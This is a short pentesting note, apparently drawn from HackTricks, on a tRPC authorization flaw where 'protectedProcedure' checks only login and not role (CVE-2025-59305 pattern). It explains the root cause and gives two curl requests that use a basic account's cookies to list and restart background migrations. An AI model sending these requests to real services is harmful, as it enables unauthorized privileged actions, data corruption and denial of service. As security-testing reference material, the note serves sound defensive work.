# tRPC `protectedProcedure` BFLA/BOLA (CVE-2025-59305 pattern). Source: HackTricks Web API Pentesting.
#
# Root cause: in tRPC, `protectedProcedure` proves AUTHENTICATION (valid session) but not
# AUTHORIZATION (role/permission). If a sensitive procedure is gated only by protectedProcedure, any
# low-privileged authenticated user can call it. Self-serve signup makes it trivially exploitable.
#
# Black-box signal: POST /api/trpc/<router>.<procedure> that succeeds for a basic account when it
# should be admin-only. tRPC v10+ JSON body is wrapped as {"input": {...}}.
#
# Vulnerable shape (no role gate):
#   retry: protectedProcedure
#     .input(z.object({ name: z.string() }))
#     .mutation(async ({ input, ctx }) => { /* restart a sensitive migration */ }),
#
# Exploit (register a normal account first, grab its cookies/headers):
#
# 1) Enumerate sensitive resources via list/all/status procedures:
curl -s -X POST 'https://<tenant>/api/trpc/backgroundMigrations.all' \
  -H 'Content-Type: application/json' \
  -b '<AUTH_COOKIES>' \
  --data '{"input":{}}'
#
# 2) Invoke a privileged action (e.g. restart a job):
curl -s -X POST 'https://<tenant>/api/trpc/backgroundMigrations.retry' \
  -H 'Content-Type: application/json' \
  -b '<AUTH_COOKIES>' \
  --data '{"input":{"name":"<migration_name>"}}'
#
# Impact to assess: data corruption via non-idempotent restarts (concurrent migration runs -> race
# conditions / partial state / silent data loss); DoS via worker/DB connection starvation.
